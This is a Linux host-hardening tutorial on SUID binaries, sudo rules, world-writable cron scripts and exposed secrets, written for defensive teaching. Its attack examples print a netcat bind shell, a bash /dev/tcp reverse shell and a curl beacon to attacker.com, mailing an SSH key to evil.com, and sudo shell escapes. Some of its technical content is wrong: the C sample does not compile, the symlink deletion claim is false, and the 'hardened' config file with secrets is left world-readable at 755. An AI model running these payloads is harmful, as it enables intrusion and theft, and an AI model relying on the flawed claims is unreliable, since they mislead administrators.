# Host Hardening: Securing System Privileges

## Overview

Host hardening focuses on preventing privilege escalation and unauthorized access through misconfigured system permissions and privileges. Key vulnerabilities:

- **SUID/SGID Programs**: Binaries running with elevated privileges containing exploitable vulnerabilities
- **Over-broad sudo Rules**: Unnecessary sudo access to powerful commands enabling privilege escalation
- **World-Writable Scripts Run as Root**: Files any user can modify that execute with root privileges via cron/timers
- **Secrets in Readable Files**: Credentials stored in files accessible to unprivileged users
- **Principle of Least Privilege**: Running processes with more permissions than necessary

### Core Issue

**Privilege is dangerous when over-granted**: A single vulnerability in a privileged program can compromise the entire system. Principle of Least Privilege: Every process and user should have only minimum required permissions.

---

## 1. SUID and SGID Programs

### What They Are

**SUID (Set User ID)**
- Executable runs with file owner's privileges, not executor's
- Marked with `s` in permissions: `rwsr-xr-x`
- Used when unprivileged user needs elevated access

**SGID (Set Group ID)**
- Executable runs with file group's privileges
- Directory: files created inherit group permissions
- Marked with `s` in group position: `rwxr-sr-x`

### Why They Exist

**Scenario: Password Change**
```
User problem:
- Users cannot modify /etc/shadow (readable only by root)
- But users need to change their password

Solution:
- /usr/bin/passwd binary owned by root with SUID
- When user runs: passwd
- It runs AS ROOT (not as user)
- Can modify /etc/shadow
- Returns to unprivileged when done

Result: User can change password without being root
```

### Vulnerable Scenario: Exploitable SUID

**Example: Buggy SUID Program**
```c
// /usr/bin/backup (owned by root, SUID bit set)
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main(int argc, char *argv[]) {
    char backup_path[256];
    
    // BUG: Buffer overflow - no bounds checking!
    strcpy(backup_path, argv[1]);
    
    // This runs as ROOT
    system(sprintf(cmd, "cp %s /backup/", backup_path));
    
    return 0;
}
```

**Attack:**
```bash
# Attacker provides input longer than 256 bytes
$ /usr/bin/backup "AAAAAAA....(256+ bytes)....AAAA/bin/sh"

# Buffer overflow overwrites return address
# Program jumps to attacker-controlled code
# Code executes with ROOT privileges
# Attacker gets root shell
```

**Result:** Complete system compromise through SUID binary vulnerability.

### Real SUID Programs at Risk

Common SUID binaries that have had exploitable vulnerabilities:

```bash
/usr/bin/passwd      # Password management (legitimate SUID)
/usr/bin/sudo        # Privilege escalation (legitimate SUID)
/usr/bin/pkexec      # PolicyKit executor (vulnerable in past)
/usr/bin/newgrp      # Group switching (past vulnerabilities)
/usr/bin/mount       # Filesystem mounting (sometimes SUID)
/usr/bin/umount      # Filesystem unmounting (sometimes SUID)
/usr/bin/chfn        # Change finger info (SUID)
/usr/bin/chsh        # Change shell (SUID)
```

### Finding SUID/SGID Programs

```bash
# Find all SUID programs
find / -perm -4000 -type f 2>/dev/null
# -4000 = SUID bit

# Find all SGID programs
find / -perm -2000 -type f 2>/dev/null
# -2000 = SGID bit

# Find world-writable files (dangerous!)
find / -perm -002 -type f 2>/dev/null

# Example output:
# -rwsr-xr-x  root  bin  /usr/bin/passwd
#    ↑
#   SUID bit set
```

### Vulnerable SUID Patterns

**Pattern 1: SUID with strcpy/sprintf**
```c
strcpy(buffer, user_input);  // Buffer overflow risk
sprintf(cmd, "%s", user_input);  // Command injection risk
```

**Pattern 2: SUID Running Interpreted Scripts**
```bash
-rwsr-xr-x root root /usr/bin/backup.sh
# Shell scripts run as root with user-controlled input
# Can be modified if any parent directory is writable
```

**Pattern 3: SUID with Shell Escape**
```bash
/usr/bin/sensible-editor  # Runs vi as root
# User can break out of editor shell with :!bash
# Gets root shell
```

**Pattern 4: SUID Without Validation**
```c
// Program runs as root but doesn't validate what it's doing
system(user_input);  // Directly executes user command as root!
```

### Prevention & Hardening

✅ **Strategy 1: Minimize SUID Programs**
```bash
# Disable SUID on unnecessary binaries
chmod u-s /usr/bin/chfn
chmod u-s /usr/bin/chsh
chmod u-s /usr/bin/newgrp

# Identify unused SUID binaries and disable
find / -perm -4000 -type f | while read file; do
    echo "$file"  # Review each one
    # Disable if not needed: chmod u-s "$file"
done
```

✅ **Strategy 2: Monitor SUID Program Execution**
```bash
# Log all SUID program usage with auditd
auditctl -a always,exit -F perm=-4000 -F auid>=1000 -k suid_execution

# Review logs
ausearch -k suid_execution
```

✅ **Strategy 3: Code Review for SUID Programs**
```bash
# If running your own SUID program, ensure:

# 1. Input validation
if (input_length > MAX_LENGTH) return error;

# 2. Use safe functions
strncpy(dest, src, sizeof(dest)-1);  // Safe copy
// Not strcpy(dest, src);  // Unsafe!

# 3. Minimal privileges
// Elevate only when needed, drop immediately after

# 4. No shell escapes
// Never call system() or shell with user input
// Use execve() with explicit argv[] instead

# 5. Proper error handling
// Don't reveal internal paths in errors
```

✅ **Strategy 4: Restrict SUID Search Paths**
```bash
# SUID programs should only search whitelisted paths
# In C code:
path = "/bin:/sbin:/usr/bin";  // Hardcoded safe paths
execve(program, args, environ);  // Don't use PATH
```

---

## 2. Over-Broad sudo Rules

### What It Is

Sudoers configuration allowing users to run commands they shouldn't with root privileges.

### Understanding sudo

**Purpose**: Allow unprivileged users temporary root access for specific tasks.

**How it works:**
```
User runs: sudo command
sudo checks: /etc/sudoers file
If allowed: command runs as root
Logging: sudoers logs all usage
```

### Vulnerable Configuration: Over-Broad sudo

**File: /etc/sudoers**

**BAD: Everyone can run everything as root**
```
# DANGEROUS - Never do this!
%wheel ALL=(ALL) ALL
%developers ALL=(ALL) ALL
developer1 ALL=(ALL) NOPASSWD: ALL
```

**What attacker can do:**
```bash
$ sudo -l
# Returns: (ALL:ALL) ALL

# Now attacker can:
$ sudo rm -rf /
$ sudo cat /etc/shadow
$ sudo /usr/bin/nc -l 4444 -e /bin/bash  # Backdoor
$ sudo crontab -e  # Modify root's cron
$ sudo vi /etc/ssh/sshd_config  # SSH config

Result: Complete system compromise
```

### Vulnerable Scenario 1: Over-Broad Access

```
Admin wants: Allow developers to restart web service

/etc/sudoers entry:
developers ALL=(ALL) /usr/bin/systemctl restart apache2

SECURE: Only restart apache2

developers ALL=(ALL) /usr/bin/systemctl
DANGEROUS: Can restart ALL services!

developers ALL=(ALL) /usr/bin/systemctl *
DANGEROUS: Can run ANY systemctl command!

developers ALL=(ALL) /usr/bin/*
DANGEROUS: Can run ANY /usr/bin/ program!

developers ALL=(ALL) ALL
CATASTROPHIC: Can run ANYTHING as root!
```

### Vulnerable Scenario 2: Shell Escape via sudo

```
Admin allows:
developer ALL=(ALL) /usr/bin/vi /etc/apache2/apache2.conf

Developer runs:
$ sudo /usr/bin/vi /etc/apache2/apache2.conf

Inside vi editor, type:
:!bash
(Or :!sh, or :!/bin/bash)

Result: Shell prompt appears with ROOT privileges
$ whoami
root
$ id
uid=0(root) gid=0(root) groups=0(root)

Complete privilege escalation!
```

### Vulnerable Scenario 3: Command Argument Injection

```
Admin allows:
developer ALL=(ALL) /usr/bin/find /home -name "*"

Developer runs:
$ sudo find /home -name * -exec rm -rf {} \;

Result: Deletes all files in /home directory!

Or:
$ sudo find /etc -name * -exec cat {} > /tmp/steal.txt \;

Result: Copies all /etc files to /tmp
```

### Vulnerable Scenario 4: Dangerous Tools with Privileges

```
Admin allows:
developer ALL=(ALL) /usr/bin/less /var/log/apache2/access.log

Developer runs:
$ sudo less /var/log/apache2/access.log

Inside less, type:
!bash
(Or :!/bin/bash)

Result: Root shell
```

**Other Dangerous Tools:**
- `vi`, `vim` - Shell escape with `:!bash`
- `less`, `more`, `man` - Shell escape with `!bash`
- `ftp`, `telnet`, `ssh` - Shell access
- `git` - Can run arbitrary commands
- `python`, `perl`, `ruby` - Execute code
- `find` - Can execute arbitrary commands with `-exec`
- `grep` - Can access any file
- `awk`, `sed` - Turing complete languages
- `rsync` - File read/modify with options

### Prevention: Secure sudo Configuration

✅ **Strategy 1: Principle of Least Privilege**
```bash
# File: /etc/sudoers
# Use visudo to edit safely:
$ sudo visudo

# GOOD: Specific command with full path
user1 ALL=(ALL) /usr/bin/systemctl restart apache2

# BETTER: Specific command without password
user1 ALL=(ALL) NOPASSWD: /usr/bin/systemctl restart apache2
# User trusted enough to not need password prompt

# GOOD: Multiple commands
user1 ALL=(ALL) /usr/bin/systemctl restart apache2, \
                /usr/bin/systemctl stop apache2, \
                /usr/bin/systemctl start apache2
```

✅ **Strategy 2: Restrict Command Arguments**
```bash
# BAD: Allows any find arguments
developer ALL=(ALL) /usr/bin/find

# GOOD: Only allow specific usage
developer ALL=(ALL) /usr/bin/find /home -type f -name "*.log"

# Note: Even with restricted arguments, use quotes in scripts
```

✅ **Strategy 3: Block Dangerous Commands**
```bash
# Never allow these with sudo:
# - Shell interpreters (bash, sh, zsh, python, ruby, perl)
# - Editors with shell escape (vi, vim, nano, emacs)
# - Tools that allow command execution (find, grep, awk, sed)
# - Package managers (apt, yum, pacman) - full system access

# If needed, use wrapper scripts:
/usr/local/bin/safe-restart.sh
# This script does ONLY what's needed, no other options
```

✅ **Strategy 4: Audit Sudoers Configuration**
```bash
# Review current sudoers
sudo cat /etc/sudoers

# Review sudoers.d directory
sudo ls -la /etc/sudoers.d/

# Check for dangerous patterns
sudo grep -r "ALL=(ALL)" /etc/sudoers*
sudo grep -r "NOPASSWD" /etc/sudoers*
sudo grep -r "^%.*ALL" /etc/sudoers*

# Monitor sudo usage
sudo tail -f /var/log/auth.log | grep sudo
```

✅ **Strategy 5: Use Wrapper Scripts**
```bash
# Instead of allowing dangerous command directly:

# BAD:
developer ALL=(ALL) /usr/bin/find

# GOOD: Create wrapper script
# File: /usr/local/bin/find_logs.sh (owned by root, not writable by others)
#!/bin/bash
# Only allows finding .log files in /var/log
find /var/log -name "*.log" -type f
exit $?

# Then in sudoers:
developer ALL=(ALL) /usr/local/bin/find_logs.sh

# Attacker cannot modify /usr/local/bin/find_logs.sh (needs root)
# Attacker cannot pass malicious arguments
```

✅ **Strategy 6: Monitor Dangerous sudo Usage**
```bash
# Log all sudo commands
sudo grep "sudo:" /var/log/auth.log

# Alert on NOPASSWD usage
sudo grep "NOPASSWD" /var/log/auth.log

# Alert on unsuccessful sudo attempts
sudo grep "sudo.*authentication failure" /var/log/auth.log

# Set up real-time alerts
sudo ausearch -k sudo_commands -ts recent
```

---


## 3. World-Writable Scripts Run as Root

### What It Is

Scripts or programs that:
1. Any user can modify (world-writable: `-rw-rw-rw-` or `-rwxrwxrwx`)
2. Execute with root privileges (via SUID, cron, systemd timer, etc.)

**Result**: Attacker modifies script → script runs as root → attacker gains root access

### Vulnerable Scenario: World-Writable Cron Script

**File: /usr/local/bin/backup.sh**
```bash
#!/bin/bash
# Backup script run by root's crontab every night

tar -czf /backups/data.tar.gz /home/*/documents/
echo "Backup completed at $(date)" >> /var/log/backups.log
```

**Permissions:**
```bash
-rwxrwxrwx root root /usr/local/bin/backup.sh
   ↑ WORLD-WRITABLE!
```

**Cron job: /etc/crontab**
```
30 3 * * * root /usr/local/bin/backup.sh
# Runs at 3:30 AM every night as root
```

**Attack:**
```bash
# 1. Attacker modifies the world-writable script
$ vi /usr/local/bin/backup.sh

# 2. Add malicious payload
#!/bin/bash
tar -czf /backups/data.tar.gz /home/*/documents/
echo "Backup completed at $(date)" >> /var/log/backups.log

# ATTACKER ADDS:
/bin/nc -l -p 4444 -e /bin/bash &  # Open backdoor as root
cp /etc/shadow /tmp/shadow.txt     # Steal password hashes
curl http://attacker.com/beacon?host=$(hostname) & # C&C checkin

# 3. Wait for cron job to run at 3:30 AM
# 4. Attacker connects to backdoor on port 4444 as ROOT
$ nc target.com 4444
# Root shell!
```

### Real-World Scenario: Shared Web Hosting

```
Administrator creates backup script in /usr/local/bin
to be run by root's crontab every day

Admin makes it world-writable by mistake (chmod 777)

User 1 (legitimate):
- Runs the backup manually
- Safe

User 2 (malicious):
- Modifies /usr/local/bin/backup.sh
- Adds: "cat /home/user1/.ssh/id_rsa | mail attacker@evil.com"
- Waits for cron job to run
- Attacker now has user1's SSH key

User 1's SSH account compromised!
```

### Finding World-Writable Files

```bash
# Find all world-writable files
find / -perm -002 -type f 2>/dev/null

# Find world-writable files in critical directories
find /usr/local/bin -perm -002 -type f
find /etc -perm -002 -type f
find /lib -perm -002 -type f
find /bin -perm -002 -type f
find /sbin -perm -002 -type f

# Find world-writable directories (attackers can create files)
find / -perm -002 -type d 2>/dev/null

# Example dangerous output:
# -rwxrwxrwx root root /usr/local/bin/backup.sh
# -rwxrwxrwx root root /etc/init.d/startup.sh
```

### Vulnerable Patterns

**Pattern 1: World-Writable Script Run by Cron**
```bash
-rwxrwxrwx root root /usr/local/bin/daily_cleanup.sh
# File in root's crontab
# Attacker can modify before it runs
```

**Pattern 2: World-Writable Directory with Running Scripts**
```bash
drwxrwxrwx root root /opt/scripts/
# Any user can create files here
# If system runs /opt/scripts/* as root (via cron)
# Attacker creates malicious scripts
```

**Pattern 3: Symlink Attack**
```bash
# World-writable directory
-rwxr-xr-x root root /tmp/

# Root runs:
/usr/local/bin/cleanup.sh
# Content:
rm -rf /tmp/*

# Attacker creates symlink:
$ ln -s /etc/shadow /tmp/important

# When root runs cleanup:
rm -rf /tmp/*  # Deletes /etc/shadow via symlink!
```

**Pattern 4: Include File Attack**
```bash
# Config script reads from world-writable location
# File: /opt/app/config.sh
source /tmp/app_config  # World-writable!

# Attacker overwrites:
$ echo 'bash -i >& /dev/tcp/attacker.com/4444 0>&1' > /tmp/app_config

# When root runs config.sh:
source /tmp/app_config  # Runs attacker's code as root
```

### Prevention & Hardening

✅ **Strategy 1: Correct File Permissions**
```bash
# Never make scripts world-writable
# BAD: chmod 777 script.sh
# GOOD:

# Script owned by root, only root can write
chmod 755 /usr/local/bin/backup.sh
# -rwxr-xr-x (owner: rwx, group: rx, others: rx)

# Or if group needs access:
chmod 750 /usr/local/bin/backup.sh
# -rwxr-x--- (owner: rwx, group: rx, others: none)

# Never any write permission for group or others!
# If you need group write, use ACLs:
setfacl -m g:admin:rwx /usr/local/bin/backup.sh
```

✅ **Strategy 2: Find and Fix World-Writable Files**
```bash
# Find world-writable files
find / -perm -002 -type f 2>/dev/null

# Fix them
find / -perm -002 -type f -exec chmod o-w {} \;
# Removes write permission for "others"

# Or fix specific directory
chmod -R o-w /usr/local/bin/
chmod -R o-w /etc/
```

✅ **Strategy 3: Secure Cron & Timer Setup**
```bash
# When creating scripts for root's crontab:

# 1. Create in secure location (not /tmp)
mkdir -p /usr/local/lib/maintenance

# 2. Set correct permissions
touch /usr/local/lib/maintenance/backup.sh
chmod 755 /usr/local/lib/maintenance/backup.sh
chown root:root /usr/local/lib/maintenance/backup.sh

# 3. Verify permissions before adding to cron
ls -la /usr/local/lib/maintenance/backup.sh
# Should show: -rwxr-xr-x root root

# 4. Add to crontab safely
crontab -e
# 30 3 * * * /usr/local/lib/maintenance/backup.sh

# 5. Verify cron entry
crontab -l
```

✅ **Strategy 4: Monitor for Changes**
```bash
# File Integrity Monitoring (FIM)
# Install tripwire or aide
apt install aide

# Initialize database
aideinit

# Check for changes
aide --check

# Alert on modifications to critical scripts
auditctl -w /usr/local/bin/ -p wa -k bin_modifications

# Review logs
ausearch -k bin_modifications
```

✅ **Strategy 5: Use systemd Timers (Safer than Cron)**
```bash
# Modern alternative: systemd timers
# More controlled than cron, can drop privileges, etc.

# File: /etc/systemd/system/backup.service
[Unit]
Description=Daily Backup
After=network.target

[Service]
Type=oneshot
User=root
# Runs as root, but can be monitored better than cron
ExecStart=/usr/local/lib/maintenance/backup.sh
StandardOutput=journal
StandardError=journal

[Install]
WantedBy=multi-user.target

# File: /etc/systemd/system/backup.timer
[Unit]
Description=Daily Backup Timer
Requires=backup.service

[Timer]
OnCalendar=*-*-* 03:30:00  # 3:30 AM daily
Unit=backup.service

[Install]
WantedBy=timers.target

# Enable and start
systemctl enable backup.timer
systemctl start backup.timer

# Advantages:
# - Script execution logged in systemd journal
# - Can set security restrictions (PrivateTmp, etc.)
# - Can limit resource usage
# - Better audit trail
```

✅ **Strategy 6: Secure Temporary Files**
```bash
# When script needs temporary files:

# BAD: Use /tmp (world-writable)
# GOOD: Use secure temp directory

# In script:
TMPDIR=$(mktemp -d /run/user/0/backup.XXXXXX)
# or for root:
TMPDIR=$(mktemp -d /root/.tmp/backup.XXXXXX)

# Create with restrictive permissions
mkdir -p "$TMPDIR"
chmod 700 "$TMPDIR"

# Use temp directory
echo "data" > "$TMPDIR/data.txt"

# Clean up
rm -rf "$TMPDIR"

# Never use:
# - /tmp without mktemp
# - /var/tmp for sensitive data
# - Files with predictable names
```

---

## 4. Secrets in Readable Files

### What It Is

Credentials, API keys, and passwords stored in files readable by unprivileged users instead of properly restricted.

**Examples:**
- Passwords in `/etc/config` (world-readable)
- SSH keys with wrong permissions
- Database credentials in readable config files
- API keys in group-readable files

### Vulnerable Scenario: Config File World-Readable

**File: /etc/app/config.php**
```php
<?php
// Application configuration

$database_host = "db.internal.com";
$database_user = "app_user";
$database_pass = "SecureDbPassword123";  // Secret!
$api_key = "sk-abc123defghi456jkl";      // Secret!
$stripe_key = "sk_live_abcd1234efgh";    // Secret!

?>
```

**Permissions: (DANGEROUS)**
```bash
-rw-r--r-- root root /etc/app/config.php
      ↑ ↑
   GROUP and OTHERS can read!
```

**Attack:**
```bash
# Any user on system can read:
$ cat /etc/app/config.php

# Or non-web user can read during exploitation:
$ grep -r "password\|api_key" /etc/

# Attacker gains:
- Database credentials → Database compromise
- API key → API endpoint abuse
- Stripe key → Payment fraud
```

### Vulnerable Scenario: SSH Key World-Readable

**File: /home/admin/.ssh/id_rsa**
```
-----BEGIN RSA PRIVATE KEY-----
MIIEpAIBAAKCAQEA2x....(private key)....
-----END RSA PRIVATE KEY-----
```

**Permissions:**
```bash
-rw-r--r-- admin admin /home/admin/.ssh/id_rsa
      ↑ ↑
   GROUP and OTHERS readable!
```

**Attack:**
```bash
# 1. Any user copies the key
$ cp /home/admin/.ssh/id_rsa /tmp/stolen_key

# 2. Set correct permissions
$ chmod 600 /tmp/stolen_key

# 3. Use key to SSH as admin
$ ssh -i /tmp/stolen_key admin@internal-server

# 4. Gain admin access to other systems
# If admin's key is used on many systems:
# Complete infrastructure compromise
```

### Vulnerable Scenario: Credentials in Web-Accessible Directory

```
Web root: /var/www/html
├── index.php
├── config.php          (web-readable!)
└── .env                (world-readable!)

Attacker access:
GET http://target.com/config.php
← Returns database credentials

GET http://target.com/.env
← Returns API keys

Both accessed without authentication!
```

### Real-World Example: AWS Credentials

**File: ~/.aws/credentials**
```
[default]
aws_access_key_id=AKIA1234567890ABCDEF
aws_secret_access_key=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY
```

**Permissions:**
```bash
-rw-r--r-- root root ~/.aws/credentials
      ↑
   Group and others readable!
```

**Impact:**
- Complete AWS account access
- Read/delete S3 buckets
- Manipulate databases (RDS)
- Launch/terminate EC2 instances
- Incur massive AWS charges
- Access secrets in AWS Secrets Manager

### Prevention & Hardening

✅ **Strategy 1: Correct File Permissions for Secrets**
```bash
# General rule: 600 for files, 700 for directories
# ONLY owner can read

# SSH keys
chmod 600 ~/.ssh/id_rsa
chmod 600 ~/.ssh/id_ed25519
ls -la ~/.ssh/id_rsa
# Should show: -rw------- (owner read/write only)

# Config files with secrets
chmod 600 /etc/app/config.php
chmod 600 /etc/database.conf
chmod 600 /etc/api.conf

# AWS credentials
chmod 600 ~/.aws/credentials
chmod 600 ~/.aws/config

# Directory permissions
chmod 700 ~/.ssh
chmod 700 ~/.aws
chmod 700 /etc/app/
```

✅ **Strategy 2: Audit File Permissions**
```bash
# Find world-readable files in sensitive locations
find /etc -perm -004 -type f 2>/dev/null

# Find group-readable secrets
find /home -name "*secret*" -perm -040 -type f 2>/dev/null
find /home -name "*config*" -perm -040 -type f 2>/dev/null

# Find readable SSH keys
find /home -name "id_rsa" -perm -044 -type f 2>/dev/null
find /home -name "id_ed25519" -perm -044 -type f 2>/dev/null

# Fix: Remove all permissions except owner
find /home -name "id_rsa" -exec chmod 600 {} \;
```

✅ **Strategy 3: Use Proper Ownership and Permissions**
```bash
# When creating config files:

# Step 1: Create file
touch /etc/app/config.php

# Step 2: Set correct owner
chown root:app /etc/app/config.php
# Now owned by root, group "app"

# Step 3: Set permissions (owner:rw, group:r, others:none)
chmod 640 /etc/app/config.php
# -rw-r----- root app

# Step 4: Only app user (via web server) can read
# Other users cannot

# If only single user needs access:
chown root:root /etc/app/config.php
chmod 600 /etc/app/config.php
```

✅ **Strategy 4: Never Hardcode Secrets**
```bash
# BAD: Hardcoded in code/config
password = "SecurePass123"
api_key = "sk-abc123"

# GOOD: Read from secure location
password = os.getenv('DB_PASSWORD')
api_key = os.getenv('API_KEY')

# Then set in environment (not in file):
export DB_PASSWORD='SecurePass123'
export API_KEY='sk-abc123'

# Or use secrets manager (better):
secret = vault.read('secret/database/password')
api_key = vault.read('secret/api/key')
```

✅ **Strategy 5: Use Secrets Management Systems**
```bash
# Modern approach: Dedicated secrets manager

# Options:
# - HashiCorp Vault
# - AWS Secrets Manager
# - Azure Key Vault
# - Kubernetes Secrets
# - 1Password / Bitwarden / LastPass

# Example with Vault:
secret = vault.read('/secret/database/password')
connection = db.connect(password=secret['value'])

# Advantages:
# - Centralized secret storage
# - Audit trail of access
# - Automatic rotation
# - No secrets in files
# - Fine-grained access control
```

✅ **Strategy 6: Secure Web Application Config**
```php
# BAD: Config in web-accessible directory
# File: /var/www/html/config.php (accessible via HTTP)
// Attacker: GET /config.php

# GOOD: Config outside web root
# Directory structure:
/var/www/           (not web-served)
├── config/
│   ├── database.php
│   ├── api.php
│   └── secrets.php
├── app/
│   └── index.php   (requires config from outside)

/var/www/html/      (web-served)
├── index.html
└── css/

# In index.php:
require_once(__DIR__ . '/../config/database.php');
// Config loaded from outside web root
// Not accessible via HTTP
```

---


## 5. Host Hardening Checklist

### File Permissions Audit

✅ Check SUID/SGID programs:
```bash
find / -perm -4000 -type f 2>/dev/null  # SUID
find / -perm -2000 -type f 2>/dev/null  # SGID
```

✅ Check world-writable files:
```bash
find / -perm -002 -type f 2>/dev/null
```

✅ Check world-writable directories:
```bash
find / -perm -002 -type d 2>/dev/null
```

✅ Check SSH key permissions:
```bash
find /home -name "id_rsa" -perm /044 -type f 2>/dev/null
```

✅ Check config file permissions:
```bash
find /etc -type f -perm -004 -name "*password*" -o -name "*config*"
```

### sudo Configuration Audit

✅ Review sudoers:
```bash
sudo visudo  # Safe edit
sudo grep -v "^#" /etc/sudoers  # View non-comments
```

✅ Check for over-broad access:
```bash
grep "ALL=(ALL)" /etc/sudoers*
grep "NOPASSWD" /etc/sudoers*
```

✅ Monitor sudo usage:
```bash
tail -f /var/log/auth.log | grep sudo
```

### Cron & Timer Audit

✅ Review all cron jobs:
```bash
# User cron jobs
crontab -l -u username

# System cron
cat /etc/crontab
ls -la /etc/cron.d/
ls -la /etc/cron.daily/

# Check permissions on cron scripts
ls -la /etc/cron.*/*.sh
```

✅ Check permissions on scripts:
```bash
find /etc/cron* -perm -002 -type f
find /usr/local/bin -perm -002 -type f
```

### Privilege Escalation Prevention

For each service/application:
- ✅ Runs with minimum necessary privileges?
- ✅ No unnecessary SUID bits?
- ✅ No overly broad sudo rules?
- ✅ No world-writable files in paths?
- ✅ Secrets in restricted files (600)?
- ✅ Secrets not in source code?
- ✅ No hardcoded credentials?
- ✅ Proper file ownership?

---

## 6. Real-World Host Hardening Examples

### Example 1: Vulnerable Web Application Setup

**BEFORE (Vulnerable):**
```bash
# Web app installed with poor permissions
-rwxrwxrwx root root /usr/local/app/update.sh
-rwxrwxrwx root root /etc/app/config.php
-rw-r--r-- root root /etc/app/database.conf
# Contains: db_pass=SecurePassword123

# Cron job
30 3 * * * root /usr/local/app/update.sh

# sudoers
developer ALL=(ALL) /usr/bin/systemctl
```

**Vulnerabilities:**
- update.sh is world-writable → Attacker modifies it
- config.php is world-writable → Attacker changes settings
- database.conf readable by everyone → Credentials leaked
- sudo allows full systemctl access → Can restart services
- Overly broad privileges

**AFTER (Hardened):**
```bash
# Fix permissions
chmod 755 /usr/local/app/update.sh
chmod 755 /etc/app/config.php
chmod 600 /etc/app/database.conf
chown root:app /usr/local/app/update.sh
chown root:app /etc/app/config.php

# Verify
ls -la /usr/local/app/update.sh
# -rwxr-xr-x root app

# Secure sudoers
developer ALL=(ALL) /usr/bin/systemctl restart apache2
# Instead of allowing all systemctl commands

# No hardcoded secrets - use environment:
export DB_PASSWORD='SecurePassword123'  # Set at runtime only
# Or use secrets manager
```

### Example 2: Secure Cron Setup

**BEFORE (Vulnerable):**
```bash
# World-writable cron script
-rwxrwxrwx root root /usr/local/bin/backup.sh

# Script content:
#!/bin/bash
tar -czf /backups/$(date +%Y%m%d).tar.gz /home/*/

# Cron job in /etc/crontab
30 3 * * * root /usr/local/bin/backup.sh
```

**Attack:**
```bash
# Attacker modifies script before 3:30 AM
echo 'cp /etc/shadow /tmp/steal.txt' >> /usr/local/bin/backup.sh

# Script runs as root at 3:30 AM
# Attacker gets shadow file
```

**AFTER (Hardened):**
```bash
# Create secure directory
mkdir -p /usr/local/lib/maintenance
chmod 755 /usr/local/lib/maintenance

# Create script with proper permissions
cat > /usr/local/lib/maintenance/backup.sh << 'EOF'
#!/bin/bash
set -e  # Exit on error

# Create secure temp directory
TMPDIR=$(mktemp -d /run/backup.XXXXXX)
trap "rm -rf $TMPDIR" EXIT

# Perform backup
tar -czf "$TMPDIR/data.tar.gz" /home/*/documents/

# Move to safe location atomically
mv "$TMPDIR/data.tar.gz" "/backups/$(date +%Y%m%d).tar.gz"

# Log success
echo "Backup completed at $(date)" >> /var/log/backup.log
EOF

# Set permissions
chmod 755 /usr/local/lib/maintenance/backup.sh
chown root:root /usr/local/lib/maintenance/backup.sh

# Verify
ls -la /usr/local/lib/maintenance/backup.sh
# -rwxr-xr-x root root

# Use systemd timer instead (better than cron)
# See section 3, Strategy 5 for systemd timer setup
```

### Example 3: Secure sudo Configuration

**BEFORE (Vulnerable):**
```bash
# File: /etc/sudoers
%developers ALL=(ALL) ALL
# Developers can run ANYTHING as root!
```

**Attack:**
```bash
developer$ sudo vi /etc/shadow
# Inside vi:
:!bash
# Root shell!

# Or:
developer$ sudo python -c "import pty; pty.spawn('/bin/bash')"
# Root shell
```

**AFTER (Hardened):**
```bash
# File: /etc/sudoers
# Allow developers specific commands only

# Restarting web server
%developers ALL=(ALL) /usr/bin/systemctl restart apache2

# Restarting app service
%developers ALL=(ALL) /usr/bin/systemctl restart myapp

# Viewing logs (read-only, no shell)
%developers ALL=(ALL) /usr/bin/tail -f /var/log/apache2/access.log
%developers ALL=(ALL) /usr/bin/tail -f /var/log/myapp/app.log

# Specific directory cleanup (with restrictions)
%developers ALL=(ALL) /usr/bin/find /tmp/myapp -type f -mtime +7 -delete

# NEVER allow these:
# %developers ALL=(ALL) /usr/bin/vi
# %developers ALL=(ALL) /usr/bin/less
# %developers ALL=(ALL) /usr/bin/find
# %developers ALL=(ALL) /usr/bin/systemctl

# Edit safely:
sudo visudo

# Verify:
sudo -l -U developer
# (ALL : ALL) /usr/bin/systemctl restart apache2
# (ALL : ALL) /usr/bin/tail -f /var/log/apache2/access.log
```

---

## 7. Host Hardening Tools

### Audit Tools
- **aide** - File Integrity Monitoring
- **lynis** - Comprehensive system hardening scanner
- **tripwire** - File change detection
- **auditd** - Linux audit framework
- **osquery** - System monitoring and security

### Permission Tools
- **stat** - View detailed file permissions
- **getfacl** / **setfacl** - View/set ACLs
- **chattr** - Set immutable file attributes

### Privilege Management
- **sudo** - Privilege delegation
- **usermod** - Modify user accounts
- **visudo** - Safe sudoers editing
- **systemctl** - Service management (alternative to direct privilege)

### Monitoring
- **auditctl** - Configure audit rules
- **ausearch** - Search audit logs
- **tail** - Monitor logs in real-time
- **grep** - Find patterns in logs

---

## 8. Key Takeaways

✅ **SUID/SGID Programs**
- Minimize SUID usage
- Audit all SUID binaries
- Never allow dangerous tools (vi, find, python) as SUID
- Monitor SUID program execution

✅ **sudo Rules**
- Apply principle of least privilege
- Never use `ALL=(ALL) ALL`
- Avoid shell-escaping tools (vi, less, find, python)
- Use specific full paths
- Audit and monitor sudo usage

✅ **World-Writable Scripts**
- Files readable/writable only by owner: 600 or 755 max
- Never world-writable (chmod 777 is dangerous)
- Secure cron scripts in protected directories
- Use systemd timers for better control

✅ **Secrets in Files**
- Secrets readable only by owner: 600 permissions
- Never hardcode secrets in source
- Use environment variables or secrets manager
- Audit file permissions regularly
- Scan for accidentally committed credentials

✅ **General Principles**
- Principle of Least Privilege (PLuP) is key
- Regular audits of permissions and configurations
- Monitor for unauthorized access
- File Integrity Monitoring for critical files
- Defense in depth: multiple layers

---

## 9. Quick Reference Commands

```bash
# SUID/SGID audit
find / -perm -4000 -type f    # SUID files
find / -perm -2000 -type f    # SGID files

# World-writable audit
find / -perm -002 -type f     # World-writable files
find / -perm -002 -type d     # World-writable directories

# Fix permissions
chmod 600 /path/to/secret
chmod 755 /path/to/script
chmod -R o-w /usr/local/bin/  # Remove world write

# sudo audit
sudo visudo                     # Safe edit
sudo -l                        # List user's permissions
sudo -l -U username            # List user's permissions

# File integrity check
ls -la /path/to/file          # View permissions
stat /path/to/file            # Detailed permissions
getfacl /path/to/file         # View ACLs

# Cron audit
crontab -l                     # User's cron jobs
cat /etc/crontab              # System cron jobs
ls -la /etc/cron.d/           # Daily cron directory

# Monitor logs
tail -f /var/log/auth.log | grep sudo   # sudo usage
grep "SUID" /var/log/audit/audit.log    # SUID execution
```

---

## Resources

**CWE-250**: Execution with Unnecessary Privileges
**CWE-266**: Incorrect Privilege Assignment
**CWE-269**: Improper Access Control
**CWE-78**: Command Injection
**OWASP**: Privilege Escalation
**Linux Hardening**: File Permissions and Security

---

**Sources**: ICYB_grp2_kb Wiki - Operating-System-Basics.md, (CLI)-‐-Command-Line-Interface.md

